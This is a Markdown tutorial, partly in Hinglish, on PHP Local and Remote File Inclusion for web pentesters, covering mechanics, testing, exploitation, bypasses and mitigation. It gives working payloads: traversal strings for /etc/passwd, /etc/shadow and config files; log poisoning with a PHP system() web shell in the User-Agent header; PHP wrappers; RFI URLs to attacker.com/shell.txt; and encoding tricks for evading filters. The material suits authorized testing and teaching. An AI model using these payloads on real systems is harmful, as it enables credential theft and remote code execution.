# Local File Inclusion (LFI) & Remote File Inclusion (RFI): Beginner to Advanced (For Cybersecurity Engineers & Web Pentesters)

> **Note:** Yeh document Local File Inclusion (LFI) aur Remote File Inclusion (RFI) ko beginner level se lekar advanced cybersecurity, exploitation, aur web pentesting level tak cover karta hai. Har concept, file inclusion mechanics, path traversal, LFI-to-RCE techniques, log poisoning, PHP wrappers, RFI exploitation, filter/WAF bypass, aur mitigation isi Markdown file ke andar explain kiya gaya hai.

---

## 1. What is File Inclusion? (Beginner)

**File Inclusion** is a vulnerability that occurs when a web application dynamically includes a file based on user-supplied input without proper validation.

**Two main types:**
- **LFI (Local File Inclusion):** Includes local files already present on the server.
- **RFI (Remote File Inclusion):** Includes files from remote servers controlled by the attacker.

**Simple Example (PHP):**
```php
$page = $_GET['page'];
include($page);
```
- Request: `?page=about.php` → includes `about.php`.
- Attacker request: `?page=../../../../etc/passwd` → includes local file.
- Attacker request: `?page=http://attacker.com/shell.txt` → includes remote file (if `allow_url_include=On`).

**Why it matters in Cybersecurity & Pentesting:**
- LFI can read sensitive files (configs, credentials, source code, `/etc/passwd`).
- LFI can be escalated to RCE via log poisoning, wrapper abuse, session files, or uploads.
- RFI can lead directly to RCE if remote include is enabled.
- Frequently found in template loaders, language files, and legacy PHP apps.

**Hinglish:** LFI matlab attacker server ki local files (jaise `/etc/passwd` ya config) read kar sakta hai. RFI matlab attacker apni hosted file server pe include karwa sakta hai, jo direct RCE ban sakta hai.

---

## 2. How File Inclusion Works (Mechanics)

### 2.1 Dynamic Include Pattern
Applications often include files based on parameters:
```php
include($_GET['page']);
require($_GET['lang']);
include_once($_COOKIE['template']);
```

### 2.2 Path Resolution
- Relative path: `include("pages/$page.php")`
- Absolute path: `include("/var/www/pages/$page.php")`
- If input is concatenated with `.php`, attacker may need null byte (legacy) or path truncation.

### 2.3 Why It's Dangerous
- User controls file path or URL.
- No allowlist or canonicalization.
- Server includes and executes/returns file contents.

---

## 3. LFI vs RFI vs Path Traversal

| Vulnerability | Attacker Controls | Impact |
| :--- | :--- | :--- |
| **LFI** | Local file path | File read, RCE via log poisoning/wrappers |
| **RFI** | Remote URL/file | Direct RCE (if enabled) |
| **Path Traversal** | File path (`../`) | Read arbitrary files (without inclusion) |
| **SSRF** | URL to fetch server-side | Internal requests, metadata access |

**Note:** LFI often involves path traversal to reach files outside intended directory.

---

## 4. Where File Inclusion Appears

- Template/page loaders (`?page=home`, `?lang=en`)
- Language file selection
- Theme selectors in CMS
- PDF/document generators
- Image/file viewers
- API endpoints accepting file names
- Admin panels with "preview" or "include" features
- Cookie/header-based file selection

---

## 5. LFI Testing Methodology

### 5.1 Step 1 - Identify Candidate Parameters
- Look for `page`, `file`, `include`, `lang`, `template`, `view`, `path`, `doc`, `img`.
- Test URL params, POST body, cookies, headers.
- Check responses for changes when value changes (e.g., page content changes).

### 5.2 Step 2 - Basic Path Traversal Probes
```text
?page=../../../../etc/passwd
?page=..%2f..%2f..%2f..%2fetc%2fpasswd
?page=....//....//....//etc/passwd
?page=/etc/passwd
```

### 5.3 Step 3 - Identify OS and Path Base
- Linux: `/etc/passwd`, `/etc/hostname`, `/proc/self/environ`
- Windows: `C:\Windows\win.ini`, `C:\boot.ini`
- Webroot paths: `/var/www/html/`, `C:\inetpub\wwwroot\`

### 5.4 Step 4 - File Wrappers & Filters
- Try PHP wrappers if PHP-based.
- Check if input is appended with `.php`; test truncation or null byte (legacy).
- Try absolute vs relative paths.

### 5.5 Step 5 - Escalate to RCE
- Log poisoning, session poisoning, PHP wrappers, `/proc/self/fd`, upload + include.
- Confirm benign callbacks/commands only.

---

## 6. LFI Exploitation Techniques (Beginner to Advanced)

### 6.1 Reading Common Files
```text
?page=/etc/passwd
?page=/etc/shadow (requires privileges)
?page=/etc/hostname
?page=/proc/self/environ
?page=/proc/self/cmdline
?page=C:\Windows\win.ini
```

### 6.2 Reading Application Source & Config
- `config.php`, `.env`, `settings.py`, `web.config`
- `composer.json`, `package.json`, `requirements.txt`
- `/var/www/html/index.php`
- Useful to discover credentials, DB configs, hidden endpoints.

### 6.3 Log Poisoning → RCE
Inject code into server logs, then include the log file via LFI:
- Apache access log: `/var/log/apache2/access.log`
- Nginx access log: `/var/log/nginx/access.log`
- Auth log: `/var/log/auth.log`
- Inject via `User-Agent`, `Referer`, or request path.

**Example flow:**
1. Send request with `User-Agent: <?php system($_GET['cmd']); ?>`.
2. Include log file: `?page=/var/log/apache2/access.log&cmd=id`.
3. PHP executes injected code from log.

**Requirements:**
- Log file readable by web server.
- PHP interpreter processes the log file content (depends on include context).

### 6.4 Session File Poisoning
- Store payload in session data (e.g., username field).
- Include session file: `/var/lib/php/sessions/sess_<PHPSESSID>`.
- Session files often contain user-controlled data.

### 6.5 `/proc/self/fd` Exploitation
- Include file descriptors of running processes.
- `/proc/self/fd/<n>` may point to temporary files or socket data.
- Useful in race conditions or when direct file write is not possible.

### 6.6 PHP Filters & Wrappers
- `php://filter` — read source with base64 encoding: `php://filter/convert.base64-encode/resource=index.php`
- `php://input` — include POST body (with `allow_url_include=On` or specific configs).
- `php://data` — data://text/plain,<?php ...?> (requires `allow_url_include=On`).
- `expect://` — direct command execution (if extension installed and enabled).
- `zip://` — include file from zip archive (requires upload of zip).
- `phar://` — include phar archive; can trigger deserialization.
- `file://` — local file inclusion.
- `glob://` — list files (rare).

### 6.7 LFI + File Upload
- Upload malicious file (image with embedded PHP, zip).
- Include uploaded file via LFI (even if extension not executed in upload dir).
- Use `phar://` or `zip://` if upload path known.

### 6.8 Apache/Nginx Specific Tricks
- `/proc/self/environ` for environment variables.
- `/proc/self/cmdline` for command-line arguments.
- Access logs and error logs.

### 6.9 Null Byte & Truncation (Legacy)
- `%00` null byte injection to terminate string (deprecated in modern PHP).
- Path truncation with long paths to bypass extension append (older systems).

---

## 7. Remote File Inclusion (RFI)

### 7.1 Prerequisites for RFI
- `allow_url_include = On` (PHP).
- `allow_url_fopen = On` (usually default).
- Application includes user-supplied URLs.

### 7.2 Basic RFI Payload
```text
?page=http://attacker.com/shell.txt
?page=http://attacker.com/shell.txt?
?page=http://attacker.com/shell.php
```
- Host a file containing PHP code (`shell.txt` with `<?php system($_GET['cmd']); ?>`).
- Include via vulnerable parameter; server fetches and executes.

### 7.3 Bypassing Extension Append
If app appends `.php` to input:
```text
?page=http://attacker.com/shell.txt?
```
The trailing `?` makes the appended `.php` part of query string, so remote file still used.

### 7.4 RFI via Other Protocols
- `ftp://`, `smb://`, `data://`, `php://input` (if `allow_url_include`).
- `data://text/plain,<?php system('id'); ?>` (requires `allow_url_include=On`).

### 7.5 RFI Limitations
- Often disabled in modern PHP defaults (`allow_url_include=Off`).
- Firewall egress restrictions may block outbound requests.
- Logs may record outbound requests.

---

## 8. Filter & WAF Bypass Techniques

### 8.1 Path Traversal Bypass
- URL encoding: `%2e%2e%2f`
- Double encoding: `%252e%252e%252f`
- Unicode/UTF-8 encoding.
- Mixed encodings: `..%2f`, `%2e%2e/`.
- Traversal variants: `....//`, `....\/`, `..;/`
- Absolute path when traversal blocked: `/etc/passwd`.

### 8.2 Extension & Suffix Bypass
- Null byte (legacy): `%00`
- Trailing `?` with remote inclusion.
- Path truncation (long paths).
- If `.php` appended, use wrappers or upload+include.

### 8.3 Wrapper Blacklist Bypass
- `php://filter` alternatives, uppercase, URL-encoded.
- `pHp://filter` (case sensitivity variations).
- Combine with traversal: `....//....//php://filter/...`

### 8.4 Keyword Filtering Bypass
- Alternative wrappers/protocols.
- Hex/Unicode encoding of wrapper names.
- Split payloads across parameters if concatenated.

---

## 9. Detection of LFI/RFI

### 9.1 Manual Detection
- Inject traversal strings and observe errors, warnings, file content.
- Use unique markers in suspected files.
- Check PHP warnings/notices for path info.

### 9.2 Automated Detection
- Use tools like `LFISuite`, `liffy`, `dotdotpwn` (authorized only).
- Fuzz parameters with traversal payloads.
- Monitor responses for file content signatures.

### 9.3 Blind LFI
- Output may not be returned; use time-based or OOB techniques.
- Include files that cause delays or outbound requests (rare).
- Log poisoning + OOB callback.

---

## 10. False Positives & Verification

- **Input reflected but not included:** Response contains input but not file content; distinguish reflection vs inclusion.
- **WAF blocking:** Response may be altered; verify with encoding variations.
- **Sanitized paths:** Traversal may be stripped; verify file content actually returned.
- **Log poisoning requirements:** Log file must be readable and parsed by PHP.
- **Wrapper availability:** Not all wrappers enabled; check configs.

---

## 11. Defense & Mitigation (For Reporting/Remediation)

- **Avoid dynamic includes based on user input:** Use allowlists of valid page names.
- **Map input to known files:** e.g., `switch($page) { case 'home': include('home.php'); }`.
- **Validate and canonicalize paths:** Reject `..`, absolute paths, null bytes.
- **Disable `allow_url_include` and `allow_url_fopen`** where not needed.
- **Open_basedir restriction** in PHP to limit accessible directories.
- **Least privilege:** Web server user should have minimal file access.
- **Remove unnecessary wrappers/extensions** (`expect://`).
- **Log monitoring:** Detect traversal attempts.
- **WAF:** Rule-based filtering (defense in depth, not sole control).

---

## 12. LFI/RFI Testing Checklist (For Web Pentesters)

- [ ] Scope and permitted testing confirmed.
- [ ] Candidate parameters identified (`page`, `file`, `lang`, etc.).
- [ ] Basic traversal payloads tested (encoded/unescaped).
- [ ] OS and path base identified.
- [ ] Common sensitive files read (passwd, configs, source).
- [ ] PHP wrappers tested (`php://filter`, `data://`, `php://input`).
- [ ] Log poisoning path identified and tested (benign payload).
- [ ] Session poisoning path tested if applicable.
- [ ] LFI + upload chaining tested.
- [ ] `/proc/self/fd`, environ, cmdline tested.
- [ ] RFI prerequisites checked (`allow_url_include`, egress).
- [ ] RFI tested with benign callback file.
- [ ] Filter/WAF bypass attempted.
- [ ] Blind LFI/OOB techniques tested.
- [ ] Impact assessed (file read, RCE, credential exposure).
- [ ] False positives filtered and confidence assigned.
- [ ] Findings documented with payloads, evidence, and remediation.

---

## 13. Tools & Practice Labs

| Category | Tools / Resources |
| :--- | :--- |
| Intercept/Proxy | Burp Suite, OWASP ZAP |
| LFI automation | `LFISuite`, `liffy`, `dotdotpwn` (authorized only) |
| Wrapper payloads | PayloadsAllTheThings (File Inclusion), HackTricks |
| Log analysis | `tail`, `grep` on local lab logs |
| Labs | PortSwigger Web Security Academy (LFI labs), PentesterLab, HackTheBox, TryHackMe, DVWA |

---

## 14. Final Note

LFI and RFI are about trusting user-controlled paths and URLs in file inclusion logic. LFI often escalates to RCE through log/session poisoning or PHP wrappers, while RFI is direct RCE when remote inclusion is enabled. Always test with benign payloads, respect scope, and document clear evidence.
